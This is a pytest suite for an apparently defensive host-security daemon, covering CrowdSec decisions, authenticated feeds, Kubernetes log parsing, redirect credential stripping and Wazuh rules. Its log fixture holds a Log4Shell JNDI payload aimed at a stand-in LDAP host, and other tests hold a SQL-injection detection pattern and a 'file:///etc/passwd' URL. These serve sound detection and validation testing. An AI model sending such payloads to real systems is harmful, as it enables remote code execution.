"""CrowdSec bouncer, authenticated feeds, Kubernetes container logs, coexistence and Wazuh files."""
import gzip
import http.server
import ipaddress
import json
import os
import re
import threading
import time
import xml.dom.minidom
from pathlib import Path

import pytest

from port_authority import coexist
from port_authority.config import Config, ConfigError, CrowdSecConfig, IntelConfig, IntelFeedConfig, WeblogConfig
from port_authority.crowdsec import CrowdSecBouncer, CrowdSecError, check_url, http_get
from port_authority.intel import IntelManager
from port_authority.lists import ListManager
from port_authority.netfetch import FetchResult, _gunzip
from port_authority.sensors.weblog import Unwrapper, WeblogSensor, pod_of

from .conftest import FakeRunner
from .test_automode import USERS

ROOT = Path(__file__).resolve().parent.parent


# ================================================================ CrowdSec
def decision(i, value, scope="Ip", type_="ban", origin="crowdsec"):
    return {"id": i, "value": value, "scope": scope, "type": type_, "origin": origin, "duration": "3h59m",
            "scenario": "crowdsecurity/ssh-bf"}


class FakeLapi:
    def __init__(self, answers):
        self.answers = list(answers)
        self.calls = []

    def __call__(self, url, headers, timeout):
        self.calls.append((url, headers))
        ans = self.answers.pop(0)
        if isinstance(ans, Exception):
            raise ans
        return json.dumps(ans).encode()


def bouncer(answers, key="k3y", allow=(), **cfg):
    c = CrowdSecConfig(enabled=True, **cfg)
    lists = ListManager()
    for a in allow:
        lists.add("allow", a)
    changes, alerts = [], []
    from port_authority.intel import IntelManager as _IM
    im = _IM(IntelConfig(), None, lists)
    b = CrowdSecBouncer(lambda: c, lambda: key, protected=im._protected, on_change=lambda: changes.append(1),
                        publish=lambda t, p: alerts.append(p), get=FakeLapi(answers))
    return b, lists, changes, alerts


def test_stream_startup_then_deltas():
    b, _, changes, _ = bouncer([
        {"new": [decision(1, "198.51.100.7"), decision(2, "203.0.113.0/24", scope="Range", origin="CAPI"),
                 decision(3, "198.51.100.8", type_="captcha"), decision(4, "FR", scope="Country"),
                 decision(5, "10.1.2.3"), decision(6, "not-an-ip"), decision(8, "0.0.0.0/0", scope="Range")],
         "deleted": None},
        {"new": [decision(7, "2001:db8:dead::1", origin="lists")], "deleted": [{"id": 1}]},
        {"new": None, "deleted": None},
    ])
    st = b.pull()
    assert b.networks() == ["198.51.100.7/32", "203.0.113.0/24"]
    assert st["decisions"] == 4 and st["skipped_protected"] == 2 and st["by_origin"] == {"crowdsec": 3, "CAPI": 1}
    url, headers = b.get.calls[0]
    assert "startup=true" in url and "scopes=ip%2Crange" in url and headers["X-Api-Key"] == "k3y"
    b.pull()
    assert "startup=false" in b.get.calls[1][0]
    assert b.networks() == ["2001:db8:dead::1/128", "203.0.113.0/24"]
    n = len(changes)
    b.pull()
    assert len(changes) == n  # nothing changed, no firewall rebuild


def test_origins_filter_is_sent():
    b, *_ = bouncer([{"new": []}], origins=["CAPI", "cscli"])
    b.pull()
    assert "origins=CAPI%2Ccscli" in b.get.calls[0][0]


def test_allow_list_wins_over_crowdsec():
    b, lists, *_ = bouncer([{"new": [decision(1, "198.51.100.7"), decision(2, "203.0.113.0/24", scope="Range")]}],
                           allow=["198.51.100.7"])
    b.pull()
    assert b.networks() == ["203.0.113.0/24"]
    lists.add("allow", "203.0.113.9")
    b.refilter()
    assert b.networks() == []


def test_errors_keep_the_last_set_and_alert_once():
    b, _, _, alerts = bouncer([{"new": [decision(1, "198.51.100.7")]}, CrowdSecError("cannot reach"),
                               CrowdSecError("cannot reach"), {"new": []}])
    b.pull()
    b.pull()
    b.pull()
    assert b.networks() == ["198.51.100.7/32"] and len(alerts) == 1 and "stay in force" in alerts[0]["body"]
    b.pull()
    assert b.status()["last_error"] is None


def test_missing_key_and_bad_urls():
    b, _, _, alerts = bouncer([], key=None)
    assert "bouncer key" in b.pull()["last_error"] and alerts
    assert check_url("http://127.0.0.1:8080/") == "http://127.0.0.1:8080"
    assert check_url("http://[::1]:8080") and check_url("http://localhost:8080") and check_url("https://lapi.example")
    for bad in ("http://lapi.example:8080", "http://10.0.0.5:8080", "ftp://127.0.0.1", "file:///etc/passwd"):
        with pytest.raises(CrowdSecError):
            check_url(bad)
    with pytest.raises(ConfigError):
        CrowdSecConfig(lapi_url="http://192.0.2.10:8080")
    with pytest.raises(ConfigError):
        CrowdSecConfig(origins=["bad origin;"])


def test_real_http_against_a_fake_lapi():
    seen = {}

    class Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):  # noqa: N802
            seen["path"], seen["key"] = self.path, self.headers.get("X-Api-Key")
            if self.headers.get("X-Api-Key") != "good":
                self.send_response(403)
                self.end_headers()
                return
            body = json.dumps({"new": [decision(1, "198.51.100.7")], "deleted": []}).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *a):
            pass

    srv = http.server.HTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    try:
        url = f"http://127.0.0.1:{srv.server_port}"
        doc = json.loads(http_get(f"{url}/v1/decisions/stream?startup=true", {"X-Api-Key": "good"}, 5))
        assert doc["new"][0]["value"] == "198.51.100.7" and seen["path"].startswith("/v1/decisions/stream")
        with pytest.raises(CrowdSecError, match="refused the bouncer key"):
            http_get(f"{url}/v1/decisions/stream", {"X-Api-Key": "bad"}, 5)
    finally:
        srv.shutdown()


# ================================================================ authenticated feeds (CrowdSec Raw IP List)
def test_feed_auth_and_refresh_defaults():
    f = IntelFeedConfig(name="cs_raw", url="https://admin.api.crowdsec.net/v1/integrations/abc/content",
                        auth_secret="crowdsec_raw")
    assert f.refresh == 86400  # the free tier may pull once a day
    assert IntelFeedConfig(name="x", url="https://example.org/l.txt").refresh == 0
    assert IntelFeedConfig(name="x", url="https://example.org/l.txt", refresh="6h").refresh == 21600
    for bad in ({"auth_secret": "user:pass"}, {"refresh": "5m"}):
        with pytest.raises(ConfigError):
            IntelFeedConfig(name="x", url="https://example.org/l.txt", **bad)
    with pytest.raises(ConfigError):
        IntelFeedConfig(name="x", url="file:///tmp/l.txt", auth_secret="cs")


def test_feed_sends_basic_auth_and_waits_its_own_refresh(tmp_path):
    seen = []

    def fetcher(url, headers, timeout):
        seen.append(headers)
        return FetchResult(200, b"198.51.100.7\n203.0.113.0/24\n")
    cfg = IntelConfig(enabled=True, feeds=[], custom=[{"name": "cs_raw", "auth_secret": "crowdsec_raw",
                                                       "url": "https://admin.api.crowdsec.net/v1/integrations/a/content"}])
    secrets = {"crowdsec_raw": "user:pa55"}
    im = IntelManager(cfg, str(tmp_path), ListManager(), fetcher=fetcher, secret_getter=secrets.get)
    assert im.update()["cs_raw"] == "updated"
    import base64
    assert seen[0]["Authorization"] == "Basic " + base64.b64encode(b"user:pa55").decode()
    assert "pa55" not in json.dumps(im.status())
    im.state["cs_raw"].last_success = time.time() - 4 * 3600  # 4h ago: intel.refresh (12h) not due, 24h either
    assert im.update()["cs_raw"] == "skipped"
    secrets.clear()
    im.state["cs_raw"].last_success = 0
    assert "missing" in im.update()["cs_raw"]


def test_gzip_bodies():
    body = "\n".join(f"198.51.100.{i}" for i in range(200)).encode()
    assert _gunzip(gzip.compress(body)) == body
    from port_authority.netfetch import FetchError
    with pytest.raises(FetchError):
        _gunzip(b"not gzip")


# ================================================================ Kubernetes container logs
NGINX = '203.0.113.9 - - [10/Dec/2026:10:00:00 +0000] "GET /?q=${jndi:ldap://x/a} HTTP/1.1" 200 5 "-" "curl/8"'
CID = "a" * 64


def test_unwrap_cri_and_docker():
    u = Unwrapper("auto")
    assert u(f"2026-12-10T10:00:00.123456789Z stdout F {NGINX}") == NGINX
    assert u("2026-12-10T10:00:00Z stdout P GET /very-long") is None
    assert u("2026-12-10T10:00:00Z stdout F -request HTTP/1.1") == "GET /very-long-request HTTP/1.1"
    assert u(json.dumps({"log": NGINX + "\n", "stream": "stdout", "time": "x"})) == NGINX
    assert u(json.dumps({"log": "part one ", "stream": "stdout"})) is None
    assert u(json.dumps({"log": "part two\n", "stream": "stdout"})) == "part one part two"
    assert u(NGINX) == NGINX  # plain lines pass through in auto mode
    assert Unwrapper("cri")(NGINX) is None and Unwrapper("docker")('{"log": 5}') is None


def test_pod_names_from_file_names():
    assert pod_of(f"/var/log/containers/ingress-nginx-controller-5f7d_ingress-nginx_controller-{CID}.log") == \
        "pod ingress-nginx/ingress-nginx-controller-5f7d (container controller)"
    assert pod_of("/var/log/nginx/access.log") == ""


class Collect:
    def __init__(self):
        self.seen = []

    def evaluate(self, obs):
        self.seen.append(obs)


def test_glob_follows_new_pods(tmp_path):
    first = tmp_path / f"web-1_shop_nginx-{CID}.log"
    first.write_text(f"2026-12-10T10:00:00Z stdout F {NGINX}\n")  # existing file: read from the end
    now = [0.0]
    pipe = Collect()
    s = WeblogSensor(WeblogConfig(path=str(tmp_path / "web-*_shop_nginx-*.log"), rescan="10s"), pipe,
                     clock=lambda: now[0])
    s.poll_once()
    assert pipe.seen == [] and s.files() == [str(first)]
    with open(first, "a") as fh:
        fh.write(f"2026-12-10T10:00:01Z stdout F {NGINX}\n")
    s.poll_once()
    assert len(pipe.seen) == 1 and pipe.seen[0].target == "pod shop/web-1 (container nginx)"
    assert "jndi" in pipe.seen[0].text and pipe.seen[0].src_ip == "203.0.113.9"
    second = tmp_path / f"web-2_shop_nginx-{'b' * 64}.log"
    second.write_text(json.dumps({"log": NGINX + "\n", "stream": "stdout"}) + "\n")  # new pod: read from start
    s.poll_once()
    assert len(pipe.seen) == 1  # not rescanned yet
    now[0] = 11
    s.poll_once()
    assert len(pipe.seen) == 2 and pipe.seen[1].target == "pod shop/web-2 (container nginx)"
    first.unlink()
    now[0] = 22
    s.poll_once()
    assert s.files() == [str(second)] and s.stats["files"] == 1
    s.stop()


def test_target_reaches_the_event():
    from port_authority.engine.pipeline import Observation, Pipeline
    from port_authority.store import EventStore
    store = EventStore(":memory:")
    p = Pipeline.build(Config(), ListManager(), store=store, mode_getter=lambda: "monitor")
    p.evaluate(Observation(sensor="weblog", src_ip="203.0.113.9", dst_port=443, text="GET /?q=${jndi:ldap://x/a}",
                           target="pod shop/web-1 (container nginx)"))
    ev = store.list_events(limit=1)[0]
    assert "target pod shop/web-1 (container nginx)" in ev["reasons"]


def test_weblog_config():
    assert WeblogConfig(path="/x/*.log").wrapper == "auto"
    for bad in ({"wrapper": "podman"}, {"rescan": "0s"}):
        with pytest.raises(ConfigError):
            WeblogConfig(path="/x", **bad)


# ================================================================ coexistence
def test_detect_tools(tmp_path):
    for pid, comm in ((1, "systemd"), (200, "crowdsec"), (300, "fail2ban-server"), (400, "Suricata-Main")):
        d = tmp_path / str(pid)
        d.mkdir()
        (d / "comm").write_text(comm + "\n")
    found = {t["tool"]: t for t in coexist.detect(str(tmp_path), exists=lambda p: p == "/var/ossec/etc/ossec.conf")}
    assert found["CrowdSec"]["running"] and found["fail2ban"]["running"] and found["Suricata"]["running"]
    assert found["Wazuh agent"]["installed"] and not found["Wazuh agent"]["running"]
    assert "Falco" not in found and "allowlist" in found["CrowdSec"]["advice"]


RULESET = """table ip suricata {
	chain ips {
		type filter hook forward priority 10; policy accept;
		queue flags bypass to 0
		ip saddr 192.0.2.1 queue num 4-5 bypass
		counter comment "not a queue rule"
	}
}
table inet port_authority {
	chain input {
		tcp dport 80 queue num 0 bypass
	}
}
table ip legacy {
	chain c {
		queue
	}
}
"""


def test_queue_conflicts(tmp_path):
    assert coexist.ruleset_queues(RULESET, ["port_authority"]) == {0, 4, 5}
    assert coexist.plan_queues({"firewall": 0, "outbound": 1, "dns": 2}, {0, 1}) == {"firewall": 3, "outbound": 4,
                                                                                    "dns": 2}
    assert coexist.plan_queues({"firewall": 7}, {0}) == {"firewall": 7}
    p = tmp_path / "nfq"
    p.write_text("    0  23456     0 2 65531     0     0        3  1\n    9  777     0 2 65531     0     0        3  1\n")
    assert coexist.bound_queues(str(p)) == {0, 9}
    assert coexist.bound_queues("/nonexistent") == set()


@pytest.fixture
def daemon(tmp_path):
    from port_authority.daemon import Daemon
    cfg = tmp_path / "config.toml"
    cfg.write_text(f'[general]\nstate_dir = "{tmp_path / "state"}"\nmode = "monitor"\n[engine]\ncustom_rules_dir = ""\n')
    d = Daemon(str(cfg), str(tmp_path / "secrets.toml"), socket_path=str(tmp_path / "pa.sock"), runner=FakeRunner(),
               require_root=False, enable_sensors=False, enable_network=False,
               group_lookup=lambda u, g: USERS.get(u, ("x", [])))
    d.setup()
    d.cfg_path = cfg
    yield d
    d.shutdown()


def call(d, uid, cmd, **args):
    return d.dispatch(d.authorizer.identify(uid, uid), cmd, args)


def test_daemon_moves_its_queues(daemon, monkeypatch):
    monkeypatch.setattr(coexist, "bound_queues", lambda: {0})
    monkeypatch.setattr(coexist, "list_ruleset", lambda: "")
    monkeypatch.setattr(coexist, "detect", lambda: [{"tool": "Suricata", "running": True, "installed": True,
                                                     "advice": "x"}])
    cfg = daemon.cfg
    daemon.warnings = []
    daemon._check_coexistence(cfg)
    assert cfg.firewall.queue_num == 1 and daemon.queue_remap == {"firewall": 1}
    assert any("NFQUEUE 0" in w for w in daemon.warnings)
    daemon.cfg_path.write_text(daemon.cfg_path.read_text() + "\n[dos]\nmax_connections = 50\n")
    assert call(daemon, 1000, "config.reload")["ok"]
    assert daemon.cfg.firewall.queue_num == 1  # the move survives a reload, no "restart needed"
    st = call(daemon, 1001, "status")["result"]["protect"]
    assert st["queue_remap"] == {"firewall": 1} and st["coexisting"] == [{"tool": "Suricata", "running": True}]
    from port_authority.cli_protect import render_protect_status
    assert any("queue 1" in line for line in render_protect_status(call(daemon, 1001, "status")["result"]["protect"]))


def test_daemon_uses_crowdsec_decisions(daemon):
    daemon.cfg.crowdsec = CrowdSecConfig(enabled=True)
    daemon.crowdsec.get = FakeLapi([{"new": [decision(1, "198.51.100.7")]}])
    daemon.crowdsec.key_getter = lambda: "k"
    daemon.crowdsec.pull()
    assert daemon.firewall.extra["intel_in"][4] == ["198.51.100.7"]
    assert call(daemon, 1001, "crowdsec.status")["result"]["enforced"] == 1
    from port_authority.cli_protect import render_crowdsec
    assert "1 networks dropped here" in render_crowdsec(call(daemon, 1001, "crowdsec.status")["result"])
    assert not call(daemon, 1001, "crowdsec.pull")["ok"]  # admin only


# ================================================================ Wazuh
def test_wazuh_files_parse_and_match_exported_fields():
    rules = (ROOT / "packaging" / "wazuh" / "port-authority_rules.xml").read_text()
    doc = xml.dom.minidom.parseString(f"<root>{rules}</root>")
    xml.dom.minidom.parse(str(ROOT / "packaging" / "wazuh" / "localfile.xml"))
    ids = [r.getAttribute("id") for r in doc.getElementsByTagName("rule")]
    assert len(ids) == len(set(ids)) and all(100700 <= int(i) <= 100719 for i in ids)
    from port_authority.export import to_json
    rec = json.loads(to_json("event", {"sensor": "weblog", "src_ip": "203.0.113.9", "score": 98,
                                       "action": "would-block"}))
    fields = {f.getAttribute("name") for f in doc.getElementsByTagName("field")}
    assert fields <= set(rec) | {"reason", "ip", "command", "user"} and rec["product"] == "port.authority"


def test_ipaddress_sanity():
    assert ipaddress.ip_network("198.51.100.7").prefixlen == 32 and os.sep == "/"


# ================================================================ redirects must not carry credentials away
def _two_servers():
    seen = {"a": [], "b": []}

    def handler(name, redirect_to=None):
        class H(http.server.BaseHTTPRequestHandler):
            def _go(self):
                seen[name].append((self.command, self.path, {k.lower(): v for k, v in self.headers.items()}))
                if self.path.startswith("/hop") and redirect_to:
                    self.send_response(302)
                    self.send_header("Location", redirect_to() + self.path[4:])
                    self.end_headers()
                    return
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b'{"new": [], "deleted": []}')
            do_GET = do_POST = _go  # noqa: N815

            def log_message(self, *a):
                pass
        return H
    b = http.server.HTTPServer(("127.0.0.1", 0), handler("b"))
    a = http.server.HTTPServer(("127.0.0.1", 0), None)
    targets = {"cross": lambda: f"http://127.0.0.1:{b.server_port}/landed", "same": lambda: "/landed",
               "ftp": lambda: "ftp://127.0.0.1/x"}
    mode = ["cross"]
    a.RequestHandlerClass = handler("a", lambda: targets[mode[0]]())
    for s in (a, b):
        threading.Thread(target=s.serve_forever, daemon=True).start()
    return a, b, seen, mode


def test_redirects_drop_credentials_and_refuse_posts():
    import urllib.error
    import urllib.request

    from port_authority.netfetch import open_url
    a, b, seen, mode = _two_servers()
    try:
        base = f"http://127.0.0.1:{a.server_port}"
        hdrs = {"Authorization": "Basic c2VjcmV0", "X-Api-Key": "k3y", "Cookie": "s=1", "User-Agent": "pa-test"}
        open_url(urllib.request.Request(base + "/hop", headers=hdrs), 5).read()
        landed = seen["b"][-1][2]
        assert landed.get("user-agent") == "pa-test"
        assert not {"authorization", "x-api-key", "cookie"} & set(landed)          # another host: no credentials
        mode[0] = "same"
        open_url(urllib.request.Request(base + "/hop", headers=hdrs), 5).read()
        assert seen["a"][-1][1] == "/landed" and seen["a"][-1][2].get("x-api-key") == "k3y"   # same host: kept
        mode[0] = "cross"
        n = len(seen["b"])
        with pytest.raises(urllib.error.HTTPError, match="refusing to follow a redirect of a POST"):
            open_url(urllib.request.Request(base + "/hop", data=b"{}", headers=hdrs), 5)
        assert len(seen["b"]) == n                                                   # the POST went nowhere else
        mode[0] = "ftp"
        with pytest.raises(urllib.error.HTTPError, match="refusing redirect to ftp"):
            open_url(urllib.request.Request(base + "/hop", headers=hdrs), 5)
        # the CrowdSec client: its key never reaches the host it is redirected to
        mode[0] = "cross"
        http_get(f"{base}/hop/v1/decisions/stream", {"X-Api-Key": "bouncer-key"}, 5)
        assert "x-api-key" not in seen["b"][-1][2] and seen["a"][-1][2]["x-api-key"] == "bouncer-key"
    finally:
        a.shutdown()
        b.shutdown()


# ================================================================ review fixes
def test_commands_fail_cleanly_instead_of_internal_error(daemon):
    r = call(daemon, 1000, "dns.update")
    assert not r["ok"] and "DNS monitoring is disabled" in r["error"]
    from port_authority.netfetch import FetchError

    def boom():
        raise FetchError("api.osv.dev: connection refused")
    daemon.cve.scan = boom
    r = call(daemon, 1000, "cve.scan")
    assert not r["ok"] and "connection refused" in r["error"] and "internal" not in r["error"]


def test_secrets_alias_and_no_input():
    from port_authority import cli
    p = cli.build_parser()
    assert p.parse_args(["secrets", "ls"]).command in ("secret", "secrets")
    assert p.parse_args(["secret", "ls"]).func is p.parse_args(["secrets", "ls"]).func

    def ask(args):
        raise EOFError
    import argparse
    assert cli.main.__code__.co_argcount <= 1
    ns = argparse.Namespace(func=ask)
    orig = cli.build_parser
    try:
        cli.build_parser = lambda: type("P", (), {"parse_args": lambda self, a=None: ns, "print_help": lambda self: None})()
        assert cli.main(["x"]) == 1
    finally:
        cli.build_parser = orig


def test_crs_import_skips_a_malformed_rule():
    from port_authority import crs
    good = ('SecRule ARGS "@rx (?i)union\\s+select" "id:942100,phase:2,block,t:urlDecodeUni,msg:\'sqli\','
            'severity:CRITICAL,tag:\'paranoia-level/1\'"')
    bad = good.replace("id:942100", "id:94x")
    out = crs.translate({"REQUEST-942.conf": bad + "\n" + good}, {})
    rules = out[0] if isinstance(out, tuple) else out
    assert [r.id for r in rules] == [942100]


def test_no_command_answers_with_an_internal_error(daemon):
    """Every command, called without arguments on a daemon where most features are off, must either work or
    explain itself. An 'internal error' means an unhandled exception (this found two real ones)."""
    skip = {"cve.scan", "update.check", "geo.update", "intel.update", "llm.test", "alerts.test", "digest.run",
            "model.retrain", "malware.scan", "fim.scan", "fim.rebaseline", "sca.run", "compliance.report",
            "hub.sync", "fleet.sync", "edge.sync", "deception.generate", "memory.scan", "playbook.run"}
    table = getattr(daemon, "commands", None) or daemon._commands
    bad = []
    for name in sorted(table):
        if name in skip:
            continue
        r = call(daemon, 1000, name)
        if not r.get("ok") and "internal error" in str(r.get("error", "")).lower():
            bad.append(name)
    assert bad == [], bad
    assert len(table) > 120


def test_feature_off_error_is_a_clean_answer(daemon):
    from port_authority.daemon_types import DaemonBase, FeatureOff
    assert daemon._need(daemon.store, "x") is daemon.store
    with pytest.raises(FeatureOff, match="DNS monitoring is not enabled"):
        DaemonBase._need(None, "DNS monitoring")
    daemon.commands["test.need"] = ("viewer", lambda a, i: daemon._need(daemon.dns_monitor, "DNS monitoring"))
    r = call(daemon, 1001, "test.need")
    assert not r["ok"] and r["error"] == "DNS monitoring is not enabled on this host"


# Wazuh decodes these into static fields; a rule must use their own options (<srcip>, <action>, ...)
WAZUH_STATIC_FIELDS = {"srcip", "dstip", "srcport", "dstport", "protocol", "action", "id", "url", "data", "extra_data",
                       "status", "system_name", "srcuser", "dstuser"}


def _wazuh_rules():
    rules = (ROOT / "packaging" / "wazuh" / "port-authority_rules.xml").read_text()
    doc = xml.dom.minidom.parseString(f"<root>{rules}</root>")
    out = []
    for r in doc.getElementsByTagName("rule"):
        parents = [n.firstChild.data for n in r.getElementsByTagName("if_sid")]
        fields = [(f.getAttribute("name"), f.firstChild.data) for f in r.getElementsByTagName("field")]
        assert not {name for name, _ in fields} & WAZUH_STATIC_FIELDS, fields  # Wazuh refuses the whole file
        # static fields have options of their own: <action>, not <field name="action">
        fields += [(tag, f.firstChild.data) for tag in ("action",) for f in r.getElementsByTagName(tag)]
        out.append({"id": int(r.getAttribute("id")), "level": int(r.getAttribute("level")),
                    "parent": int(parents[0]) if parents else None, "fields": fields,
                    "description": r.getElementsByTagName("description")[0].firstChild.data})
    return out


def _wazuh_match(rules, record):
    """The way Wazuh walks a rule tree: a rule fires when its parent fired and every <field> matches a field
    that is present; of the children that match, the one with the highest level wins (ties: file order)."""
    def fires(rule):
        return all(name in record and record[name] is not None and re.search(rx, str(record[name]))
                   for name, rx in rule["fields"])

    def walk(parent_id):
        kids = sorted((r for r in rules if r["parent"] == parent_id), key=lambda r: -r["level"])
        for r in kids:
            if fires(r):
                return walk(r["id"]) or r
        return None
    return walk(None)


def test_wazuh_rules_fire_on_real_exported_records(tmp_path):
    """Not a running Wazuh manager (CI job wazuh-rules does that): the shipped rules evaluated over records
    produced by the real store and exporter, so a renamed field or action label is noticed here."""
    from port_authority.bus import EventBus
    from port_authority.export import to_json
    from port_authority.store import EventStore
    bus, seen = EventBus(), []
    for topic in ("event", "audit"):
        bus.subscribe(topic, lambda topic, rec: seen.append(json.loads(to_json(topic, rec))))
    store = EventStore(str(tmp_path / "pa.db"), per_source_limit_per_min=1000, bus=bus)
    cases = [("weblog", "flagged", 100701), ("weblog", "would-block", 100702), ("nfqueue", "dropped", 100703),
             ("nfqueue", "dropped+banned", 100703), ("authlog", "banned", 100703), ("dos", "limited", 100703),
             ("weblog", "throttled", 100703), ("weblog", "dropped+llm-banned", 100703),
             ("ebpf", "flagged", 100704), ("fim", "flagged", 100704), ("shield", "dropped", 100704),
             ("malware", "flagged", 100704), ("memory", "flagged", 100704)]
    for sensor, action, _ in cases:
        store.add_event(ts=1.0, sensor=sensor, src_ip="203.0.113.9", proto="tcp", score=90, action=action,
                        reasons=["x"], excerpt="GET /")
    store.add_audit(uid=0, user="root", role="admin", command="mode", args={"mode": "enforce"}, ok=True)
    rules = _wazuh_rules()
    assert len(seen) == len(cases) + 1
    for (sensor, action, want), rec in zip(cases, seen):
        got = _wazuh_match(rules, rec)
        assert got and got["id"] == want, (sensor, action, got and got["id"])
        for var in re.findall(r"\$\((\w+)\)", got["description"]):
            assert rec.get(var) is not None, (got["id"], var)          # every $(field) in the text is filled
    audit = _wazuh_match(rules, seen[-1])
    assert audit["id"] == 100711 and all(seen[-1].get(v) for v in re.findall(r"\$\((\w+)\)", audit["description"]))
    ban = json.loads(to_json("ban", {"ip": "203.0.113.9", "reason": "score 98", "added_by": "auto"}))
    assert _wazuh_match(rules, ban)["id"] == 100710
    assert _wazuh_match(rules, {"type": "event", "product": "something else", "action": "dropped"}) is None
